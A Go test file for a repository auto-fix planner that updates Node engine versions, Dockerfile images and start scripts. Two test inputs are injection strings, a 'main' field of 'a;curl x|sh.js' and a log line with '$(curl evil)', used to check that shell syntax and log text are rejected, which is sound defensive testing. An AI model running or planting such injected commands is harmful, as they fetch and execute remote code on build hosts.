package repofix

import (
	"strings"
	"testing"

	"github.com/glincker/levelrail/internal/diagnose"
)

func files(m map[string]string) Reader {
	return func(p string) (string, bool, error) {
		s, ok := m[p]
		return s, ok, nil
	}
}

func TestPlan(t *testing.T) {
	t.Parallel()
	rail := Source{BuildType: "railpack"}
	docker := Source{BuildType: "dockerfile", BuildPath: "web/Dockerfile"}
	for _, tc := range []struct {
		name string
		src  Source
		ev   Evidence
		in   map[string]string
		path string
		want string
	}{
		{"engines added, order and indent kept", rail, Evidence{NodeMajor: 22}, map[string]string{"package.json": "{\n    \"name\": \"a\",\n    \"b\": [1, 2]\n}\n"}, "package.json", "{\n    \"name\": \"a\",\n    \"b\": [1, 2],\n    \"engines\": {\n        \"node\": \"22.x\"\n    }\n}\n"},
		{"engines replaced", rail, Evidence{NodeMajor: 22}, map[string]string{"package.json": `{"engines": {"node": ">=18 <20", "npm": "9"}}`}, "package.json", `{"engines": {"node": "22.x", "npm": "9"}}`},
		{"engines already right", rail, Evidence{NodeMajor: 22}, map[string]string{"package.json": `{"engines": {"node": ">=22"}}`}, "", ""},
		{"dockerfile image", docker, Evidence{NodeMajor: 22}, map[string]string{"web/Dockerfile": "FROM node:18.1-alpine AS deps\nRUN x\nFROM node:18\n"}, "web/Dockerfile", "FROM node:22-alpine AS deps\nRUN x\nFROM node:22\n"},
		{"digest pin left alone", docker, Evidence{NodeMajor: 22}, map[string]string{"web/Dockerfile": "FROM node:18@sha256:abc\n"}, "", ""},
		{"start from main in base dir", Source{BuildType: "railpack", BaseDir: "api"}, Evidence{MissingStart: true}, map[string]string{"api/package.json": "{\n  \"main\": \"./lib/run.js\",\n  \"scripts\": {\n    \"test\": \"x\"\n  }\n}", "api/lib/run.js": ""}, "api/package.json", "{\n  \"main\": \"./lib/run.js\",\n  \"scripts\": {\n    \"test\": \"x\",\n    \"start\": \"node lib/run.js\"\n  }\n}"},
		{"main with shell syntax is ignored", rail, Evidence{MissingStart: true}, map[string]string{"package.json": `{"main": "a;curl x|sh.js"}`, "a;curl x|sh.js": ""}, "", ""},
		{"duplicate key refused", rail, Evidence{NodeMajor: 22}, map[string]string{"package.json": `{"engines": {}, "engines": {}}`}, "", ""},
		{"nothing to run", rail, Evidence{MissingStart: true}, map[string]string{"package.json": `{"name": "a"}`}, "", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, err := Plan(tc.src, tc.ev, files(tc.in))
			if err != nil {
				t.Fatal(err)
			}
			if tc.path == "" {
				if len(got) != 0 {
					t.Fatalf("want no fix, got %+v", got)
				}
				return
			}
			if len(got) != 1 || got[0].Path != tc.path || got[0].After != tc.want {
				t.Fatalf("got %+v\nwant %q", got, tc.want)
			}
		})
	}
}

func TestPlanDockerfileAndDiff(t *testing.T) {
	t.Parallel()
	got, err := Plan(Source{BuildType: "railpack"}, Evidence{NoBuildPlan: true}, files(map[string]string{"go.mod": "module x"}))
	if err != nil || len(got) != 1 {
		t.Fatalf("plan: %+v %v", got, err)
	}
	f := got[0]
	if !f.NewFile || f.SwitchBuildType != "dockerfile" || f.Diff[0].Op != "+" || !strings.HasPrefix(f.Diff[0].Text, "FROM golang") {
		t.Fatalf("fix: %+v", f)
	}
	d := diffLines("a\nb\nc\nd\ne\nf\n", "a\nb\nc\nd\nX\nf\n")
	var b strings.Builder
	for _, l := range d {
		b.WriteString(l.Op + l.Text)
	}
	if b.String() != " b c d-e+X f" {
		t.Fatalf("diff: %q", b.String())
	}
}

func TestEvidenceCarriesNoLogText(t *testing.T) {
	t.Parallel()
	in := diagnose.Input{RecentLogLines: []string{
		`The engine "node" is incompatible with this module. Expected version ">=22 $(curl evil)". Got "18.0.0"`,
		"Railpack could not determine how to build the app.",
	}}
	ev := EvidenceFrom(in, diagnose.Analyze(in))
	if ev != (Evidence{NodeMajor: 22, NoBuildPlan: true}) {
		t.Fatalf("evidence: %+v", ev)
	}
}

func TestDigestNamesTheTarget(t *testing.T) {
	t.Parallel()
	base := Source{BuildType: "railpack", Instance: "https://github.com", Repo: "acme/web", Base: "main"}
	digest := func(change func(*Source)) string {
		t.Helper()
		src := base
		change(&src)
		got, err := Plan(src, Evidence{NodeMajor: 22}, files(map[string]string{"package.json": `{"name": "a"}`}))
		if err != nil || len(got) != 1 {
			t.Fatalf("plan: %+v %v", got, err)
		}
		return got[0].Digest
	}
	want := digest(func(*Source) {})
	if digest(func(*Source) {}) != want {
		t.Fatal("digest is not stable")
	}
	for name, change := range map[string]func(*Source){
		"instance": func(s *Source) { s.Instance = "https://ghe.example.com" },
		"repo":     func(s *Source) { s.Repo = "acme/other" },
		"base":     func(s *Source) { s.Base = "next" },
	} {
		if digest(change) == want {
			t.Errorf("same digest for another %s", name)
		}
	}
}
